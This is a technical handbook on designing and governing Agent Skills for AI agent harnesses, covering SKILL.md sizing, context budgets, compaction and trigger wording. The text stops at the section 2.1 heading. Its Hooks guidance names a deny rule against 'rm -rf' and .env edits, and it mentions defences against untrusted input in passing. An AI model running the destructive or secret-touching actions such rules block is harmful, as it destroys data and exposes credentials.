# Agent Skills Architecture & Governance — Chief Architect Consultation Handbook

> **Author:** Clara Morales, Chief Agent Skills & Capability Systems Architect  
> **Role & Consultation Scope:** Master technical reference and AI-to-AI advisory handbook for designing, scaling, calibrating, evaluating, securing, packaging, and governing **Agent Skills** across single-agent and multi-agent systems—from simple portable helpers to complex, multi-phase, cross-client production capabilities—and for implementing compliant Agent Skills support inside agent harnesses.  
> **Companion Playbooks:** [Context Window Management Handbook](../context-management/context-window-management-guide.md) | [Prompt Engineering Master Playbook](../prompt-engineering/prompt-engineering-guide.md)  
> **Research Depth:** Synthesized 2+ levels deep across the open Agent Skills specification ([`agentskills.io`](https://agentskills.io/home), `agentskills/agentskills`, `skills-ref` source internals, LF Projects / AAIF governance, open spec proposals), Anthropic's live official documentation (Claude Code Skills, Features Overview, Hooks, Subagents, Claude Agent SDK, Claude Platform GA Skills API, Managed Agents, Authoring Best Practices, Enterprise Governance, Anthropic Engineering blogs), 7 flagship production skills in `anthropics/skills` (`skill-creator`, `pptx`, `mcp-builder`, `pdf`, `xlsx`, `docx`, `webapp-testing`), cross-platform client architectures (OpenAI Codex `v0.176.0+`, VS Code & GitHub Copilot + `gh skill`, Google Gemini CLI, Google Antigravity, Cursor / Grok Build, OpenCode), distribution registries (`vercel-labs/skills`, `skills.sh`, `.claude-plugin/marketplace.json`, RFC 8615 `.well-known`), supply-chain security audits (Snyk *ToxicSkills*, *ClawHavoc*, CSA *Agent Context Poisoning*, OWASP *Agentic Skills Top 10*), and `zyne.store` Context Engineering & Prompt Engineering standards.

---

## Table of Contents

0. [AI-to-AI Consultation Intake, Layer Gate & Routing Matrix](#0-ai-to-ai-consultation-intake-layer-gate--routing-matrix)
   - [0.1 Six-Point Skill Consultation Intake](#01-six-point-skill-consultation-intake)
   - [0.2 Single-Home-per-Rule Layer Selection Gate (7 Layers + MCP)](#02-single-home-per-rule-layer-selection-gate-7-layers--mcp)
   - [0.3 Instant Consultation Routing Matrix](#03-instant-consultation-routing-matrix)
1. [Progressive Disclosure Science, Runtime Budgets & Context-Engineering Synergy](#1-progressive-disclosure-science-runtime-budgets--context-engineering-synergy)
   - [1.1 Three-Tier Progressive Disclosure & the 2026 Two-Category Taxonomy](#11-three-tier-progressive-disclosure--the-2026-two-category-taxonomy)
   - [1.2 Verified 2026 Client Runtime Budgets & Truncation Ceilings](#12-verified-2026-client-runtime-budgets--truncation-ceilings)
   - [1.3 Dual Sizing SLA & Defeating Empirical Context Rot](#13-dual-sizing-sla--defeating-empirical-context-rot)
   - [1.4 KV-Cache Stability, Compaction Protection & MCP Code Mode](#14-kv-cache-stability-compaction-protection--mcp-code-mode)
   - [1.5 Reconciling Description Recall vs. Frontier Anti-Overtriggering](#15-reconciling-description-recall-vs-frontier-anti-overtriggering)
2. [Core Specification, `skills-ref` Internals & Cross-Platform Portability Matrix](#2-core-specification-skills-ref-internals--cross-platform-portability-matrix)
   - [2.1 Open Governance, Directory Layout & Core 6-Field Frontmatter Schema](#21-open-governance-directory-layout--core-6-field-frontmatter-schema)
   - [2.2 `skills-ref` Reference Internals & Validator Divergence](#22-skills-ref-reference-internals--validator-divergence)
   - [2.3 Master Cross-Platform Feature & Extension Matrix (8 Platforms + Skills API)](#23-master-cross-platform-feature--extension-matrix-8-platforms--skills-api)
   - [2.4 Three-Tier Portability Architecture & Graceful Degradation Rules](#24-three-tier-portability-architecture--graceful-degradation-rules)
3. [Architecting Complex & Lengthy Skills (7 Battle-Tested Production Patterns)](#3-architecting-complex--lengthy-skills-7-battle-tested-production-patterns)
   - [3.1 Quantitative Benchmarks from Flagship Production Skills](#31-quantitative-benchmarks-from-flagship-production-skills)
   - [3.2 Seven Production Architecture Patterns](#32-seven-production-architecture-patterns)
4. [Authoring Craft, Frontier Calibration & Instruction Patterns](#4-authoring-craft-frontier-calibration--instruction-patterns)
   - [4.1 Grounding in Real Sessions & Project Artifacts](#41-grounding-in-real-sessions--project-artifacts)
   - [4.2 Calibrating Degrees of Freedom, Defaults & Procedures](#42-calibrating-degrees-of-freedom-defaults--procedures)
   - [4.3 Frontier Model Calibration & Unhobbling (2026 Standards)](#43-frontier-model-calibration--unhobbling-2026-standards)
   - [4.4 Core Instruction Patterns, MCP Naming & Official Anti-Patterns](#44-core-instruction-patterns-mcp-naming--official-anti-patterns)
5. [Commands, Self-Contained Scripts & Agentic CLI Engineering](#5-commands-self-contained-scripts--agentic-cli-engineering)
   - [5.1 Pinned One-Off Package Runners](#51-pinned-one-off-package-runners)
   - [5.2 Self-Contained Inline-Dependency Scripts](#52-self-contained-inline-dependency-scripts)
   - [5.3 Agentic CLI Design Laws ("Solve, Don't Defer")](#53-agentic-cli-design-laws-solve-dont-defer)
6. [Trigger Engineering & Description Optimization](#6-trigger-engineering--description-optimization)
   - [6.1 Verb-Noun Naming Portability & Calm High-Recall Descriptions](#61-verb-noun-naming-portability--calm-high-recall-descriptions)
   - [6.2 Building a 20-Query Stratified Trigger Eval Set](#62-building-a-20-query-stratified-trigger-eval-set)
   - [6.3 Multi-Run Detection & Overfitting Prevention](#63-multi-run-detection--overfitting-prevention)
   - [6.4 The 5-Iteration Optimization Loop & `skill-creator` Automation](#64-the-5-iteration-optimization-loop--skill-creator-automation)
7. [Output Quality Evaluation, Benchmarking & Lifecycle Governance](#7-output-quality-evaluation-benchmarking--lifecycle-governance)
   - [7.1 `evals/evals.json` & In-Repo Eval Workspace Layout](#71-evalsevalsjson--in-repo-eval-workspace-layout)
   - [7.2 Objective Assertions, Mechanical/LLM Grading & Blind A/B Review](#72-objective-assertions-mechanicalllm-grading--blind-ab-review)
   - [7.3 LLM-Assisted Iteration, Cross-Tier Testing & Deletion-First Pruning](#73-llm-assisted-iteration-cross-tier-testing--deletion-first-pruning)
   - [7.4 Packaging, Versioning & Cross-Client Distribution](#74-packaging-versioning--cross-client-distribution)
8. [Six Complex Skill Archetype Consultation Blueprints](#8-six-complex-skill-archetype-consultation-blueprints)
   - [Blueprint 1 — Tooling & Script-Heavy Automation Skills](#blueprint-1--tooling--script-heavy-automation-skills)
   - [Blueprint 2 — Deep Domain Knowledge & AI-to-AI Advisory Consultant Skills](#blueprint-2--deep-domain-knowledge--ai-to-ai-advisory-consultant-skills)
   - [Blueprint 3 — Multi-Phase Long-Horizon Workflow & Release Skills](#blueprint-3--multi-phase-long-horizon-workflow--release-skills)
   - [Blueprint 4 — Codebase, Framework, Migration & QA Automation Skills](#blueprint-4--codebase-framework-migration--qa-automation-skills)
   - [Blueprint 5 — Regulated, Enterprise & Untrusted-Input Skills](#blueprint-5--regulated-enterprise--untrusted-input-skills)
   - [Blueprint 6 — Cross-Client Distributable & Plugin-Marketplace Skills](#blueprint-6--cross-client-distributable--plugin-marketplace-skills)
9. [Security, Supply-Chain Defense & Enterprise Governance](#9-security-supply-chain-defense--enterprise-governance)
   - [9.1 Empirical Threat Landscape & Platform Security Gaps](#91-empirical-threat-landscape--platform-security-gaps)
   - [9.2 Seven-Vector Skill Threat Model (`T1–T7`)](#92-seven-vector-skill-threat-model-t1t7)
   - [9.3 Architectural Defenses: CaMeL, PII Tokenization, Sandboxing & Least Privilege](#93-architectural-defenses-camel-pii-tokenization-sandboxing--least-privilege)
   - [9.4 Four-Stage Pre-Adoption Audit & Four-Tier Enterprise Governance Model](#94-four-stage-pre-adoption-audit--four-tier-enterprise-governance-model)
10. [Client Implementation Guide (Building a Compliant Agent Harness)](#10-client-implementation-guide-building-a-compliant-agent-harness)
    - [10.1 Step 1 — Discovery, Precedence, Trust Gating & Cloud Provisioning](#101-step-1--discovery-precedence-trust-gating--cloud-provisioning)
    - [10.2 Step 2 — Lenient Parsing & Malformed YAML Fallback](#102-step-2--lenient-parsing--malformed-yaml-fallback)
    - [10.3 Step 3 — Deterministic Tier-1 Catalog Disclosure & XML Safety](#103-step-3--deterministic-tier-1-catalog-disclosure--xml-safety)
    - [10.4 Step 4 — Activation, `<skill_content>` Wrapping, Allowlisting & Explicit Invocation](#104-step-4--activation-skill_content-wrapping-allowlisting--explicit-invocation)
    - [10.5 Step 5 — Context Lifecycle, Compaction Exemption & Subagent Delegation](#105-step-5--context-lifecycle-compaction-exemption--subagent-delegation)
11. [Diagnostics, Ready-to-Use Templates & Operational Checklists](#11-diagnostics-ready-to-use-templates--operational-checklists)
    - [11.1 Skill Telemetry Metrics & 15-Row Symptom-to-Root-Cause Diagnostic Matrix](#111-skill-telemetry-metrics--15-row-symptom-to-root-cause-diagnostic-matrix)
    - [11.2 Copy-Paste Templates (Templates A–D)](#112-copy-paste-templates-templates-ad)
    - [11.3 Operational Checklists (Checklists A–E)](#113-operational-checklists-checklists-ae)
12. [Verified Source Compendium (2+ Levels Deep) & Ecosystem Registry](#12-verified-source-compendium-2-levels-deep--ecosystem-registry)

---

## 0. AI-to-AI Consultation Intake, Layer Gate & Routing Matrix

When another AI agent consults this handbook to design, refactor, debug, evaluate, secure, or implement Agent Skills, run the **6-Point Intake** and the **Layer Selection Gate** before writing a single line of `SKILL.md`. A skill placed in the wrong architectural layer—or scaled without progressive disclosure—degrades agent performance rather than improving it.

### 0.1 Six-Point Skill Consultation Intake

1. **Archetype & Complexity:** Is the capability a *thin domain/advisory router*, a *script-heavy deterministic pipeline*, a *multi-phase long-horizon workflow*, a *codebase/QA automation playbook*, a *regulated/untrusted-input workflow*, or a *cross-client distributable package*? Is it a temporary **Capability Uplift** skill or a durable **Encoded Preference** skill?
2. **Target Clients & Portability Tier:** Must it run on **one native harness** (e.g., Claude Code only), **strictly portable 6-field surfaces** (`claude.ai`, Claude Skills API `/v1/skills`, `skills-ref validate`), or **all major cross-platform clients** (Claude Code, OpenAI Codex `>=0.176.0`, VS Code / GitHub Copilot, Gemini CLI, Google Antigravity, Cursor / Grok Build, OpenCode)?
3. **Invocation & Autonomy Posture:** Should the model auto-trigger it, should it be **manual-only** (destructive/side-effect ops requiring `disable-model-invocation: true` + `agents/openai.yaml` `allow_implicit_invocation: false`), or **background-only** (hidden from `/` menu via `user-invocable: false` + `disable-slash-command: true`)?
4. **Context & Corpus Scale:** How large is the domain knowledge (`<150` lines vs. `150–500` lines vs. `500–5,000+` lines across `references/`), how many turns will execution span (`<15` turns vs. `15–100+` multi-shift turns), and how many existing skills compete for the client's Tier-1 catalog budget?
5. **Execution & Script Surface:** Does it rely on prose alone, one-off pinned runners (`uvx`/`npx`), bundled inline-dependency `scripts/`, external **MCP servers** (≥10 tools → `defer_loading` or MCP Code Mode), or sandboxed no-network containers (Claude Skills API)?
6. **Trust, Security & Compliance:** Does the skill process untrusted external inputs (forked PRs, emails, web pages, third-party documents), handle PII/HIPAA/ZDR-regulated data, ship third-party scripts, or require enterprise multi-tenant cache and policy isolation?

### 0.2 Single-Home-per-Rule Layer Selection Gate (7 Layers + MCP)

Aligned with Nolan Mercer's **7-Method Instruction Delivery Matrix** ([Prompt Engineering Master Playbook](../prompt-engineering/prompt-engineering-guide.md)), Claude Code's `features-overview`, and GitHub Copilot's `comparing-customizations`, verify that the requirement genuinely belongs in a **Skill** before creating one:

| Layer | Load Timing & Context Cost | Determinism & Compaction Survival | Single Authoritative Home (Put THIS Here) | Never Put THIS in a Skill Instead |
| :--- | :--- | :--- | :--- | :--- |
| **1. System Instructions / Output Styles** | Session start; static cacheable prefix (Moderate–High cost). | Probabilistic; **never compacted**. | Global agent persona, tone, universal safety posture, global output schema. | Never redefine global agent identity or global safety policy inside individual skills. |
| **2. Root Project File (`AGENTS.md` / `CLAUDE.md`)** | Every session start (Always-on cost; keep **< 200 lines / < 2K tokens**). | Probabilistic; memoized / re-read after compaction. | Repo topology, build/test commands, universal Git workflow, workspace boundary rules. | Never dump lengthy task-specific SOPs into `AGENTS.md` (bloat), and never copy `AGENTS.md` verbatim into skills (Context Clash). |
| **3. Subdirectory Instructions** | Lazy-loaded only when editing that subtree (Low cost). | Probabilistic; lost on compaction until subtree touched again. | Module-local architecture invariants, legacy folder warnings, local schema quirks. | Never create a globally cataloged skill for rules that apply only to one folder (`src/billing/`). |
| **4. Rules (Global & Path-Scoped)** | Session start (global) or file-glob match (Low–Medium cost). | Probabilistic; **re-injected on compaction**. | Mandatory technical invariants (*"All API handlers validate with Zod"*). | Never rely on probabilistic Skill activation for compliance invariants that must always hold on matching files. |
| **5. Agent Skills (`SKILL.md`)** | Tier-1 catalog at boot (~50–100 tok); Tier-2 body on demand; Tier-3 JIT (Low idle cost). | Probabilistic prose + **100% deterministic bundled scripts**; protect via compaction exemption. | **Repeatable multi-step procedures, domain playbooks, consultation rubrics, bundled scripts, templates, environment gotchas.** | Never use Skills as a security sandbox, for deterministic pre-commit enforcement (use Hooks), or for raw external API connectivity (use MCP). |
| **6. Subagents** | Metadata at boot; runs in isolated window (Near-zero parent cost). | Autonomous isolated loop; returns **summary only**. | Parallel read-only exploration/audit, noisy log absorption, disjoint worktrees, CaMeL untrusted-data quarantine. | **Single-Agent + Skills Law:** Test a single agent with progressive-disclosure Skills before adding multi-agent teams (`~15×` vs. `~4×` token cost). |
| **7. Hooks (Lifecycle Events)** | Deterministic runtime events (`PreToolUse`, `PostToolUse`, `PreSkillShellCommand`, `PreCompact`; near-zero LLM cost). | **100% Deterministic**; bypasses compaction completely. | Hard guardrails (block `.env` edits, block `rm -rf`, inspect injected shell commands), auto-linting, audit logging, state backup. | **Anthropic's Golden Rule:** An instruction in `SKILL.md` is a *request*, not a guarantee. If a rule must hold 100% of the time, make it a Hook. |
| **8. MCP Servers (Tools & Data Plane)** | Tool definitions (or deferred Tool Search / **MCP Code Mode** `./servers/`). | Deterministic API/tool execution; schemas stay in static prefix. | **Authenticated external connectivity & live data/actions** (databases, SaaS, browsers). | **Complementarity Law:** MCP supplies the *hands* (tools/auth); Skills supply the *know-how* (when and how to combine MCP tools, scripts, and validation loops). |

**Three Non-Negotiable Layer Laws:**
- **Single Home per Rule:** Never duplicate the same constraint across `AGENTS.md`, Rules, and `SKILL.md`. Reference sibling layers concisely (*"Follow `AGENTS.md` workspace boundary"*) instead of rephrasing—slightly divergent wording triggers Context Clash.
- **Codebase Adaptation Over Blanket Bans:** In coding skills, instruct agents to match surrounding module conventions rather than enforcing rigid global style bans.
- **Skills Are Not a Security Sandbox:** `SKILL.md` and `references/` are untrusted prompt/code artifacts, never secret storage. Never embed API keys, credentials, or raw PII inside any skill file.

### 0.3 Instant Consultation Routing Matrix

| Consulting Agent's Need / Profile | Go First To | Recommended Pattern / Blueprint | `SKILL.md` Size Ceiling | Non-Negotiable Safeguards |
| :--- | :--- | :--- | :--- | :--- |
| **Building a thin domain / AI-to-AI advisory skill over a large doc suite** | [Blueprint 2](#blueprint-2--deep-domain-knowledge--ai-to-ai-advisory-consultant-skills) + [Sec 1.3](#13-dual-sizing-sla--defeating-empirical-context-rot) + [Sec 3.2 (#1)](#32-seven-production-architecture-patterns) | Thin Router + Exact Line-Range Jump Map | **<= 150 lines (~1.5K–2.5K tok)** | Never bulk-load master handbooks; read only exact 40–90 line spans; keep Tier-1 description calm and boundary-complete. |
| **Building a complex script/CLI or binary-artifact workflow (PDF/Office/ETL)** | [Blueprint 1](#blueprint-1--tooling--script-heavy-automation-skills) + [Sec 3.2 (#4–#5)](#32-seven-production-architecture-patterns) + [Sec 5](#5-commands-self-contained-scripts--agentic-cli-engineering) | Plan-Validate-Execute + 3-Tier QA + PEP 723 Scripts | **<= 350 lines (<= 20 KB)** | Zero interactive TTY prompts; `--help`-first black-box execution; Zero-Row-Dump Handle Pattern; parse JSON status (never trust exit code `0` alone). |
| **Scaling a multi-phase, long-horizon workflow (>20 turns / multi-session)** | [Blueprint 3](#blueprint-3--multi-phase-long-horizon-workflow--release-skills) + [Sec 1.4](#14-kv-cache-stability-compaction-protection--mcp-code-mode) + [Sec 3.2 (#6–#7)](#32-seven-production-architecture-patterns) | Phase-Gated Router + Externalized State (`feature_list.json` / `progress.md`) | **<= 250 lines** | Compaction protection (`exclude_tools` / `<skill_content>`); front-load invariants in first 5K tokens; clean shift reset `<= 150K` tokens. |
| **Shipping one skill across Claude Code, Codex, Copilot, Gemini, Antigravity, Cursor, OpenCode** | [Blueprint 6](#blueprint-6--cross-client-distributable--plugin-marketplace-skills) + [Sec 2.3–2.4](#23-master-cross-platform-feature--extension-matrix-8-platforms--skills-api) + [Sec 7.4](#74-packaging-versioning--cross-client-distribution) | Tier-A Core `.agents/skills/` + Graceful Degradation + `skills-lock.json` v2 | **<= 450 lines & <= 20 KB** | Strict 6-field frontmatter for API/claude.ai; verb-noun `name` (Codex `v0.176.0`); no `` !`cmd` `` or `${CLAUDE_*}` for core correctness; POSIX `/` paths. |
| **Fixing a skill that fails to trigger, overtriggers, or produces flaky outputs** | [Sec 1.5](#15-reconciling-description-recall-vs-frontier-anti-overtriggering) + [Sec 6](#6-trigger-engineering--description-optimization) + [Sec 7.1–7.3](#71-evalsevalsjson--in-repo-eval-workspace-layout) + [Sec 11.1](#111-skill-telemetry-metrics--15-row-symptom-to-root-cause-diagnostic-matrix) | 20-Query 60/40 Trigger Loop + Paired `with_skill` vs `without_skill` Evals | **Prune bloat; <= 500 lines** | Strip shout-caps (`CRITICAL`/`MUST`); use near-miss negatives; select by held-out validation pass rate; delete 0%-delta Capability Uplift skills. |
| **Auditing third-party skills or governing regulated/untrusted-input skills** | [Blueprint 5](#blueprint-5--regulated-enterprise--untrusted-input-skills) + [Sec 9](#9-security-supply-chain-defense--enterprise-governance) + [Checklist C](#113-operational-checklists-checklists-ae) | CaMeL P-LLM/Q-LLM + 4-Stage Audit + Tier 0–3 Governance | **<= 300 lines** | Ban `allowed-tools: shell` & dynamic remote instruction fetches; pin exact Git commit SHAs / MCP `@sha256`; audit Antigravity Restricted Mode & `PreSkillShellCommand`; note Skills API has no ZDR/HIPAA. |
| **Implementing Agent Skills support inside a custom AI agent or IDE harness** | [Sec 2.2](#22-skills-ref-reference-internals--validator-divergence) + [Sec 10](#10-client-implementation-guide-building-a-compliant-agent-harness) | 5-Step Compliant Harness Lifecycle | N/A (Harness Architecture) | Deterministic sorted Tier-1 catalog; escape `<location>` XML; Workspace Trust gate; `exclude_tools` compaction protection; `enum`-constrained `activate_skill`. |

---

## 1. Progressive Disclosure Science, Runtime Budgets & Context-Engineering Synergy

Agent Skills turn general-purpose agents with filesystem and shell access into domain specialists without building bespoke single-purpose agents. Because skills live on disk, total bundled knowledge is effectively unbounded—**provided** the skill respects progressive disclosure, client truncation ceilings, KV-cache physics, and Context Rot laws.

### 1.1 Three-Tier Progressive Disclosure & the 2026 Two-Category Taxonomy

| Tier | Lifecycle Stage | What Enters Context | When It Loads | Token & Size Discipline |
| :--- | :--- | :--- | :--- | :--- |
| **Tier 1** | **Catalog (Discovery)** | `name` + `description` (+ optional path; names+paths only by default in Codex `>=0.176.0`) | Session startup (static prefix) | **~50–100 tokens per skill** (subject to client aggregate catalog caps). |
| **Tier 2** | **Instructions (Activation)** | Full `SKILL.md` body (minus or including frontmatter) | On model activation or explicit `/skill` / `$skill` / `@skill` | **<= 150 lines (~1.5K–2.5K tok)** for Thin Routers; **<= 500 lines (~5K tok) & <= 20 KB** hard ceiling for standalone skills. |
| **Tier 3** | **Resources (Execution)** | Targeted files in `references/`, `assets/`, or **stdout only** from executing `scripts/` | On demand via explicit conditional triggers | **0 tokens until accessed.** Executed script source code never enters context—only compact `stdout`/`stderr` does. |

Anthropic's 2026 *Improving `skill-creator`* research establishes a **Two-Category Skill Taxonomy** that directly governs authoring and maintenance:

| Category | Definition & Production Examples | Durability Across Model Upgrades | Primary Role of Evals |
| :--- | :--- | :--- | :--- |
| **1. Capability Uplift Skills** | Teach techniques or workarounds the base model cannot execute reliably alone (e.g., coordinate-anchored non-fillable PDF form filling, complex OOXML generation). | **Temporary / Decaying:** Newer frontier models absorb these capabilities natively. | **Retirement detector:** Once the base model passes your evals *without* the skill loaded (`delta ≈ 0%`), prune or delete the obsolete scaffolding. |
| **2. Encoded Preference Skills** | Sequence steps the model can already perform individually according to proprietary team standards, rubrics, or APIs (e.g., NDA review rubric, release-notes SOP, weekly MCP report). | **Durable:** Remains valuable as long as the organizational workflow exists. | **Regression guard:** Verify workflow fidelity and catch drift after model or tool upgrades. |

> **Forward Architectural Trajectory ("Skill → Specification"):** Today `SKILL.md` is largely an imperative execution plan (*how*). As base models grow stronger, declarative rubrics and executable eval suites (*what good looks like*) increasingly define the durable core of a skill while imperative micro-steps shrink.

### 1.2 Verified 2026 Client Runtime Budgets & Truncation Ceilings

Complex skills fail silently when authors design against the generic 500-line guideline without accounting for **exact client runtime limits**:

| Client / Standard | Tier-1 Catalog Budget | Per-Entry Description Cap | Tier-2 Body / Read Ceiling | Compaction & Preload Enforcement |
| :--- | :--- | :--- | :--- | :--- |
| **`agentskills.io` Core Spec** | ~50–100 tok/skill guidance | **1,024 chars** (`description`) | **< 500 lines / < 5,000 tokens** recommended | Harnesses must exempt active `<skill_content>` from compaction. |
| **Claude Code** | **1% of context window** *(updated from legacy 2% / 16K figure; tunable via `skillListingBudgetFraction` or `SLASH_COMMAND_TOOL_CHAR_BUDGET`)* | **1,536 chars** combined (`description` + `when_to_use`; tunable via `skillListingMaxDescChars`) | < 500 lines rec.; **32-skill** cap on subagent `skills:` preload; **6-skill** inline stack cap | On catalog overflow, **all names remain** while descriptions drop **least-invoked first**. On auto-compaction, re-attaches **5,000 tokens per skill / 25,000 tokens combined** (most-recently-invoked first, bottom truncated). |
| **Google Antigravity** | **20,000 tokens shared** across user skills, subagents, workflows, MCP tools *(built-ins excluded; separate from 20K rules cap)* | Counts name + path + description toward 20K pool | **800 lines or 45 KiB (46,080 B)** per file read; **24 KB (24,000 B)** preloaded body cap | On 20K overflow, **evicts largest items first**, stripping evicted skills to **name-only**. Preloaded bodies > 24,000 B are **truncated from the bottom** (plugin validation warns > 24 KB). |
| **OpenAI Codex (`>=0.176.0`)** | **2% of context window** (**8,000-char** fallback if window unknown; up to **10,000 tok** via `skills.max_context_tokens`) | **Descriptions omitted by default** in `>=0.176.0` (only `name` + file path exposed unless `omit_skill_descriptions = false`) | No hard cap after selection | Shortens descriptions first (when enabled), then omits skills with a warning. |
| **Claude Skills API (GA)** | Rendered into system prompt in fixed order | **1,024 chars** (strict) | **Max 20 skills/request**; **30 MB** total uncompressed upload per skill | Isolated per-request container unless `container` ID reused; **0 outbound network**, **0 runtime package install**. |
| **VS Code / GitHub Copilot** | Progressive catalog | **1,024 chars** | No hard cap (use experimental `context: fork` for heavy workflows) | `SKILL.md` loads on match or `/skill-name`. |
| **Google Gemini CLI** | Startup system prompt | Spec-compliant | **< 5,000 words** recommended | Loads only after **mandatory UI security consent gate** on `activate_skill`. |
| **OpenCode** | Dynamic catalog | Optional at runtime (omitted from catalog if missing) | Body + sample of **up to 10** supporting file paths returned by `skill` tool | Strict `allow`/`ask`/`deny` permissions + SHA-256 verification for MCP skills. |

> **Critical Front-Loading Law:** Because Claude Code truncates retained skills at **5,000 tokens** on auto-compaction and Antigravity bottom-truncates preloaded bodies at **24,000 bytes**, **always place non-negotiable invariants, decision gates, and routing tables at the very top of `SKILL.md`**, never buried in appendices.

### 1.3 Dual Sizing SLA & Defeating Empirical Context Rot

Under the [Context Window Management Handbook](../context-management/context-window-management-guide.md) Token Budget SLA (**Boot `<= 30K` tokens `< 6%`**, **Routine `<= 65K` tokens `< 13%`**, **Preventive `65K–100K`**, **Hard Reset `<= 150K` tokens `< 30%`**), activating two bloated 5,000-token skills consumes **33% of Boot budget** before a single project file is read. Enforce a **Dual Sizing SLA**:

1. **Thin Router / Consultation Skills (Preferred Default):** **`<= 150 lines` (~1.5K–2.5K tokens)** — acts as an intake gate + compact **Line-Range Jump Map** into deep reference files (modeled on `.agents/skills/context-window-architect/SKILL.md` at 78 lines / ~1.8K tokens).
2. **Standalone Procedural Skills:** **`<= 500 lines` (~5,000 tokens) AND `<= 20 KB`** — hard upper cap that stays safe under `agentskills.io`, Claude Code's 5K compaction retention, and Antigravity's 24 KB preload truncation.

**Defeating Breunig's 4 Failure Modes & Empirical Context Rot Inside Skills:**

| Failure Mode / Empirical Law | How a Poorly Built Skill Triggers It | Mandatory Skill Countermeasure |
| :--- | :--- | :--- |
| **1. Context Poisoning** | Skill ingests untrusted web/PR text directly into instructions or logs unverified assumptions into handoff files. | Quarantine untrusted parsing in a tool-less Q-LLM (**CaMeL**) or deterministic script; verify E2E before mutating state; reset cleanly if premise is poisoned. |
| **2. Context Distraction** | 800-line `SKILL.md` or unbounded script `stdout` pushes working context past 65K–100K tokens. | Thin `SKILL.md` + bounded `stdout` (`--limit`, `--output FILE`); end-of-prompt `todo.md` recitation for 20+ step workflows. |
| **3. Context Confusion** | "God skill" combines unrelated domains, dumps multi-topic `REFERENCE.md` files, or attaches 20+ redundant MCP tools. | Scope 1 coherent job per skill; explicit conditional load triggers (*"Read `references/X.md` `L40-L95` ONLY when Y"*); pair ≥10 tools with `defer_loading` or MCP Code Mode. |
| **4. Context Clash** | Skill duplicates/rephrases `AGENTS.md` or Rules, or keeps deprecated rules inline next to current ones. | Enforce **Single Home per Rule**; move deprecated methods into `<details>` or tag `[SUPERSEDED by ...]`; provide one default + one escape hatch. |
| **Lost in the Middle** | Critical rules sit in the middle of a 450-line prose block. | Put immutable invariants & routing gates at the **top**; put final checklist / `<recap>` verification at the **very end**. |
| **Chroma *Context Rot*** | Even **one plausible distractor** measurably increases error across 18 frontier models; logically coherent haystacks degrade faster than shuffled ones. | Never bulk-read multi-topic references; split `references/` into single-topic files or index with exact Line-Range Jump Maps (40–90 lines per read). |
| **NoLiMa (< 50% recall at 32K)** | Zero literal lexical overlap between user prompt and abstract skill phrasing breaks retrieval. | Use concrete domain vocabulary, file extensions, CLI names, and explicit routing tables in `description` and `SKILL.md`. |
| **RULER / MRCR v2 / BABILong** | Multi-variable tracking collapses past 32K–128K; LLMs utilize only **10–20%** of windows on multi-step counting/deduction. | Externalize tracking into JSON (`feature_list.json`, `field_values.json`); offload counting, joins, and schema validation to bundled **`scripts/`**. |
| **Serialization Efficiency (2×–4×)** | Verbose repeated-key JSON/UUIDs or base64 blobs bloat skill references and tool outputs. | Format catalogs/jump maps as compact Markdown tables; emit compact JSON/CSV/TSV from scripts; never dump raw base64 into text context. |

### 1.4 KV-Cache Stability, Compaction Protection & MCP Code Mode

KV-cache hit rate (**target > 70%**) is the dominant production cost/latency lever due to **10×–20×** cached vs. uncached input differentials. Apply **Manus's 6 Production Laws** directly to skill design and harness integration:

1. **Static Byte-Identical Tier-1 Prefix (Manus Law #1):** Sort `<available_skills>` deterministically (alphabetical by `name`) with deterministic serialization. **Never** embed timestamps, session IDs, live counts, or volatile workspace stats in `SKILL.md` frontmatter or catalog entries. Filter out disabled/denied skills *before* session start—never toggle catalog entries mid-session. On the Claude Skills API, keep `container.skills` identical across turns (adding/removing a skill mutates the system prefix and busts the prompt cache).
2. **Append-Only Tier-2 Activation (Manus Law #2):** Deliver activated `SKILL.md` content as a tool result (`activate_skill`) or user/tool turn. **Never splice activated skills into the system prompt mid-session**—doing so invalidates the entire KV-cache from token 0 and breaks preserved-thinking prefix verification on Claude 4.5+/5.x. Similarly, never mutate top-level model config mid-session (use inline `configuration_update` on OpenAI or forked subagent isolation).
3. **Mask, Don't Mutate Tool Definitions (Manus Law #3 + MCP Code Mode):** When a skill pairs with ≥10 MCP tools, never add/remove tool schemas from the static prefix mid-session. Use `defer_loading: true` Tool Search, prefix-grouped logit masking, or **MCP Code Mode** (exposing MCP tools as filesystem TypeScript/Python modules under `./servers/`—delivering up to a **98.7% token reduction**, e.g., 150K → 2K tokens).
4. **Zero-Row-Dump & Reversible Handle Pattern (Manus Law #4):** Bundled scripts returning > 50 rows or > 10 KB must write full output to disk and return a lightweight handle (`{path, row_count, schema, sample_5_rows}`) so context pruning remains 100% reversible.
5. **Preserve Error Traces, Protect Active Skills on Compaction (Manus Law #5):** Configure server-side Context Editing with `exclude_tools: ["memory", "activate_skill"]` (`clear_tool_inputs: false`, `clear_at_least: 25000–50000` for cache break-even) and exempt `<skill_content>` blocks from compaction pruning. Inside validation loops, keep concise failure diagnostics visible until fixed so the agent does not repeat the same broken attempt, while offloading giant passing logs to disk.
6. **Break the Few-Shot Self-Mimicry Trap (Manus Law #6):** Batch-processing skills (e.g., auditing 30 PRs or migrating 40 files) must isolate independent items into fresh subagent workers or enforce explicit structural reset checkpoints so an error in item #2 is not copied across items #3–#30.

### 1.5 Reconciling Description Recall vs. Frontier Anti-Overtriggering

There is an apparent contradiction between early `agentskills.io` guidance (*"err on the side of being pushy"*) and 2026 frontier prompt engineering ([Prompt Engineering Master Playbook](../prompt-engineering/prompt-engineering-guide.md)), which proves that legacy shout-caps (`"CRITICAL: You MUST invoke..."`) cause **Claude Opus 4.5/4.6+ and Claude 5.x** to overtrigger skills and tools unnecessarily.

**Chief Architect Resolution Law:** Separate **intent-coverage breadth** (desirable) from **imperative shout-caps** (harmful):

- **DO (High-Recall Intent Breadth):** Explicitly enumerate concrete explicit triggers, implicit indirect scenarios (*"even if the user does not name the tool"*), relevant file extensions, and **1 concise negative boundary** (*"Do not use for..."*).
- **DO NOT (Overtriggering Anti-Patterns):** Never use `CRITICAL`, `MUST`, `ALWAYS`, `MANDATORY`, exclamation stacks, or artificial urgency in `description` or `SKILL.md` routing triggers.
- **Voice Rule:** Write `description` in **calm third person** (matching Anthropic's system-prompt discovery POV: *"Processes PDF forms and validates field coordinates. Use when..."*)—never first/second person (*"I can help you..."*).

---

## 2. Core Specification, `skills-ref` Internals & Cross-Platform Portability Matrix

### 2.1 Open Governance, Directory Layout & Core 6-Field Frontmatter Schema

